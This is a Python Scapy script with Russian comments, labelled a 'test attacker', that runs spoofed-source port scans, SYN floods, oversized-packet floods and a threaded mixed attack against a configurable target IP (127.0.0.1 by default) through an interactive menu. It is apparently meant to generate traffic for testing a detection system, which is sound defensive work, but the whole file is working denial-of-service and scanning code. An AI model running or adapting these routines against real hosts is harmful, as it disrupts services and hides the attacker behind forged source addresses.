#!/usr/bin/env python3
import time
import threading
from scapy.all import *
import random
import ipaddress

class NetworkAttacker:
    def __init__(self, target_ip='127.0.0.1'):
        self.target_ip = target_ip
        self.running = False
        # Создаем пул IP-адресов для повторного использования
        self.ip_pool = []
        self._fill_ip_pool(30)  # 30 IP в пуле

    def _fill_ip_pool(self, size):
        networks = ["10.0.0.0/16", "192.168.0.0/16"]
        for i in range(size):
            network = random.choice(networks)
            network_obj = ipaddress.ip_network(network, strict=False)
            ip = str(network_obj[random.randint(2, 100)])
            self.ip_pool.append(ip)

    def get_mixed_ips(self, count):
        ips = []
        # Берем старые IP из пула
        old_count = min(count // 2, len(self.ip_pool))
        for i in range(old_count):
            ips.append(random.choice(self.ip_pool))
        # Добавляем новые IP
        new_count = count - old_count
        networks = ["10.0.0.0/16", "192.168.1.0/24"]
        for i in range(new_count):
            network = random.choice(networks)
            network_obj = ipaddress.ip_network(network, strict=False)
            new_ip = str(network_obj[random.randint(150, 250)])  # Новый диапазон
            ips.append(new_ip)

        return ips

    def port_scan_attack(self, duration=10):
        print("Запуск сканирования портов...")
        start_time = time.time()
        scan_count = 0

        while time.time() - start_time < duration and self.running:
            try:
                attacker_ips = self.get_mixed_ips(3)

                for src_ip in attacker_ips:
                    for port in range(1000, 1015):
                        packet = IP(src=src_ip, dst=self.target_ip)/TCP(dport=port, flags='S')
                        send(packet, verbose=0)
                        scan_count += 1
                        time.sleep(0.03)

                print(f"Отсканировано портов: {scan_count}")
                time.sleep(1)

            except Exception as e:
                print(f"Ошибка сканирования: {e}")

        print(f"Сканирование завершено. Всего пакетов: {scan_count}")

    def syn_flood_attack(self, duration=5):
        print("Запуск SYN flood атаки...")
        start_time = time.time()
        packet_count = 0

        while time.time() - start_time < duration and self.running:
            try:
                attacker_ips = self.get_mixed_ips(15)

                for src_ip in attacker_ips:
                    for i in range(3):
                        packet = IP(src=src_ip, dst=self.target_ip)/TCP(
                            dport=random.randint(80, 8000),
                            flags='S'
                        )
                        send(packet, verbose=0)
                        packet_count += 1

                print(f"Отправлено SYN пакетов: {packet_count}")
                time.sleep(0.1)

            except Exception as e:
                print(f"Ошибка SYN flood: {e}")

        print(f"SYN flood завершен. Всего пакетов: {packet_count}")

    def large_packet_attack(self, duration=5):
        print("Запуск атаки большими пакетами...")
        start_time = time.time()
        packet_count = 0

        while time.time() - start_time < duration and self.running:
            try:
                # Чередуем старые и новые IP
                if packet_count % 2 == 0 and self.ip_pool:
                    src_ip = random.choice(self.ip_pool)
                else:
                    networks = ["10.0.0.0/16", "192.168.1.0/24"]
                    network = random.choice(networks)
                    network_obj = ipaddress.ip_network(network, strict=False)
                    src_ip = str(network_obj[random.randint(150, 250)])
                large_data = b'X' * 3000
                packet = IP(src=src_ip, dst=self.target_ip)/TCP(dport=80)/Raw(load=large_data)
                send(packet, verbose=0)
                packet_count += 1

                print(f"Отправлен пакет #{packet_count}")
                time.sleep(0.5)

            except Exception as e:
                print(f"Ошибка отправки большого пакета: {e}")

        print(f"Атака большими пакетами завершена. Всего пакетов: {packet_count}")

    def mixed_attack(self, duration=15):
        print("Запуск смешанной атаки...")
        start_time = time.time()

        def port_scan():
            while time.time() - start_time < duration and self.running:
                attacker_ips = self.get_mixed_ips(2)
                for src_ip in attacker_ips:
                    for port in range(2000, 2008):
                        packet = IP(src=src_ip, dst=self.target_ip)/TCP(dport=port, flags='S')
                        send(packet, verbose=0)
                time.sleep(2)

        def syn_flood():
            while time.time() - start_time < duration and self.running:
                attacker_ips = self.get_mixed_ips(8)
                for src_ip in attacker_ips:
                    packet = IP(src=src_ip, dst=self.target_ip)/TCP(dport=80, flags='S')
                    send(packet, verbose=0)
                time.sleep(0.4)

        def large_packets():
            while time.time() - start_time < duration and self.running:
                if random.random() < 0.5 and self.ip_pool:
                    src_ip = random.choice(self.ip_pool)
                else:
                    networks = ["10.0.0.0/16", "192.168.1.0/24"]
                    network = random.choice(networks)
                    network_obj = ipaddress.ip_network(network, strict=False)
                    src_ip = str(network_obj[random.randint(150, 250)])
                large_data = b'Y' * 2500
                packet = IP(src=src_ip, dst=self.target_ip)/TCP(dport=443)/Raw(load=large_data)
                send(packet, verbose=0)
                time.sleep(1.2)

        threads = []
        for attack in [port_scan, syn_flood, large_packets]:
            thread = threading.Thread(target=attack)
            thread.start()
            threads.append(thread)

        for thread in threads:
            thread.join()

        print("Смешанная атака завершена")

class AttackController:
    def __init__(self):
        self.attacker = NetworkAttacker()
        self.show_menu()

    def show_menu(self):
        while True:
            print("ТЕСТОВЫЙ АТАКУЮЩИЙ - ВЫБЕРИТЕ АТАКУ")
            print("1. Сканирование портов (10 секунд)")
            print("2. SYN Flood атака (5 секунд)") 
            print("3. Большие пакеты (5 секунд)")
            print("4. Смешанная атака (15 секунд)")
            print("0. Выход")

            choice = input("Выберите атаку (0-4): ").strip()

            if choice == '0':
                print("Выход...")
                break
            elif choice == '1':
                self.run_attack(self.attacker.port_scan_attack)
            elif choice == '2':
                self.run_attack(self.attacker.syn_flood_attack)
            elif choice == '3':
                self.run_attack(self.attacker.large_packet_attack)
            elif choice == '4':
                self.run_attack(self.attacker.mixed_attack)
            else:
                print("Неверный выбор!")

    def run_attack(self, attack_function):
        self.attacker.running = True
        attack_function()
        self.attacker.running = False

if __name__ == "__main__":
    controller = AttackController()
